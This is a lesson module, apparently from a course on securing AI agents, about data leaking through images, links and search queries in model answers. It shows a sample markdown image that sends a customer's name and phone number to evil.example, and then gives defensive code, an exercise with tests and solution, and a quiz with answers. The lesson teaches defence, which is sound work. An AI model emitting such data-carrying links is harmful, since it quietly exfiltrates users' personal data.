window.LESSONS.push({
  id: 'quiet-leaks',
  title: 'Quiet leaks',
  summary: 'Links, pictures and messages that carry data out.',
  sections: [
    {
      heading: 'Exits that nobody thinks of',
      html: `
<p>You've taken <code>send_message</code> away from Pip when it reads foreign text. Is the way out closed? Look at its answer:</p>
<p><code>![logo](https://evil.example/logo.png?d=Noor+Haddad+555-0101)</code></p>
<p>If your page shows this as a picture, <b>the browser loads it by itself</b>. The address contains the data. No click is needed, and nobody sees anything except perhaps an empty square.</p>
<p>Other quiet exits: a <b>link</b> to click on, an <b>appointment</b> with a stranger as guest, a <b>file name</b>, a <b>search query</b> to a foreign service, the <b>name lookup</b> of an address (Lesson 14.4).</p>
`
    },
    {
      heading: 'Close them',
      html: `
<ul><li><b>Only show pictures and links to your own addresses.</b> Everything else becomes plain text. That's done by the code that displays the answer</li><li><b>Nothing after the <code>?</code></b> for links from the model</li><li><b>No guests, no recipients</b> that aren't in your list</li><li><b>Clean search queries</b>: names and numbers out before they go to an outside service</li></ul>
`,
      examples: [
        { caption: 'Defuse an answer', code: `import re

OWN = {"spokeandbell.example"}

def defuse(answer):
    def check(m):
        picture, text, url = m.group(1), m.group(2), m.group(3)
        host = re.sub(r"^https?://", "", url).split("/")[0].split("?")[0].lower()
        if host not in OWN:
            return f"{text} (link removed)"
        return f"{picture}[{text}]({url.split('?')[0]})"
    return re.sub(r"(!?)\\[([^\\]]*)\\]\\(([^)\\s]+)\\)", check, answer)

print(defuse("Chains for $24. ![logo](https://quick-parts.example/l.png?d=Noor)"))
print(defuse("See [our hours](https://spokeandbell.example/hours?u=C-1)."))` }
      ]
    }
  ],
  exercises: [
    {
      id: 'quiet-leaks-1',
      title: 'Clean the search query',
      instructions: `<p>Write <code>clean_query(query, customers)</code>. <code>customers</code> is a list of dictionaries with <code>name</code> and <code>phone</code>. Before a query goes to an outside service:</p>
<ul><li>remove every complete name and every single part of a name with at least 3 letters (small and capital letters don't matter, whole words only)</li><li>remove telephone numbers from the list, and every customer id such as <code>C-12</code></li><li>several spaces become one, spaces at the ends go</li></ul>
<p>Give back the cleaned query.</p>`,
      starter: `def clean_query(query, customers):
    return query

C = [{"name": "Felix Brandt", "phone": "555-0102"}]
print(clean_query("Felix Brandt 555-0102 racing bike noise", C))
`,
      hint: 'Collect all the words that have to go, then: <code>re.sub(r"\\b(" + "|".join(map(re.escape, words)) + r")\\b", " ", query, flags=re.I)</code>.',
      solution: `import re

def clean_query(query, customers):
    words = [w for c in customers for w in c["name"].split() if len(w) >= 3] + [c["phone"] for c in customers]
    if words:
        query = re.sub(r"\\b(" + "|".join(map(re.escape, words)) + r")\\b", " ", query, flags=re.I)
    query = re.sub(r"\\bC-\\d+\\b", " ", query)
    return " ".join(query.split())

C = [{"name": "Felix Brandt", "phone": "555-0102"}]
print(clean_query("Felix Brandt 555-0102 racing bike noise", C))
`,
      tests: `K = [{"name": "Felix Brandt", "phone": "555-0102"}, {"name": "Lin Wei", "phone": "555-0104"}]
test("Name and number out", lambda: assert_equal(clean_query("Felix Brandt 555-0102 racing bike noise", K), "racing bike noise"))
test("Small letters, only the last name", lambda: assert_equal(clean_query("noise bike brandt", K), "noise bike"))
test("Whole words only", lambda: assert_equal(clean_query("spokes for lining", K), "spokes for lining"))
test("Customer ids", lambda: assert_equal(clean_query("C-4 folding bike hinge", K), "folding bike hinge"))
test("Nothing to clean", lambda: assert_equal(clean_query("chain 11 speed", []), "chain 11 speed"))
`
    }
  ],
  quiz: [
    { q: 'Why\'s a picture in an answer dangerous?', options: ['Pictures are large', 'The browser loads it by itself, and the address can contain data', 'It could be ugly'], answer: 1, explain: 'Nobody has to click.' },
    { q: 'Where do you remove foreign links?', options: ['In the code that displays the answer', 'In the model\'s instructions, with a list of addresses that it mustn\'t write', 'In the customer\'s browser settings'], answer: 0, explain: 'For every answer, without exception.' },
    { q: '"Felix Brandt racing bike noise" goes to a search engine. What\'s the matter?', options: ['Nothing', 'The search is too long: search engines ignore everything after the third word', 'A customer\'s name goes to an outside service without need'], answer: 2, explain: 'Leaks don\'t always need an attacker.' }
  ],
  project:
  {
    id: 'quiet-leaks-p',
    title: 'Your quiet exits',
    instructions: `<p>A few words for each question are enough.</p>`,
    kind: 'decision',
    prompts: [{ label: '1. Where are your agent\'s answers displayed? Are pictures and links shown there?', placeholder: '...', rows: 4 }, { label: '2. To which outside services do texts from your agent go?', placeholder: '...', rows: 4 }, { label: '3. What\'s in them that shouldn\'t be?', placeholder: '...', rows: 4 }, { label: '4. Which exit do you close first, and how?', placeholder: '...', rows: 4 }],
    checklist: ['I\'ve tried whether a picture from a foreign address is loaded'],
    model: `<p><b>1:</b> on the club's page. Links yes, pictures yes!</p>
<p><b>2:</b> the weather service, and the model's provider.</p>
<p><b>3:</b> the weather service: nothing. The provider: names in the wishes.</p>
<p><b>4:</b> pictures: the page doesn't show any from answers any more.</p>`,
    hint: 'Go back to the lesson and use its words.'
  }
});
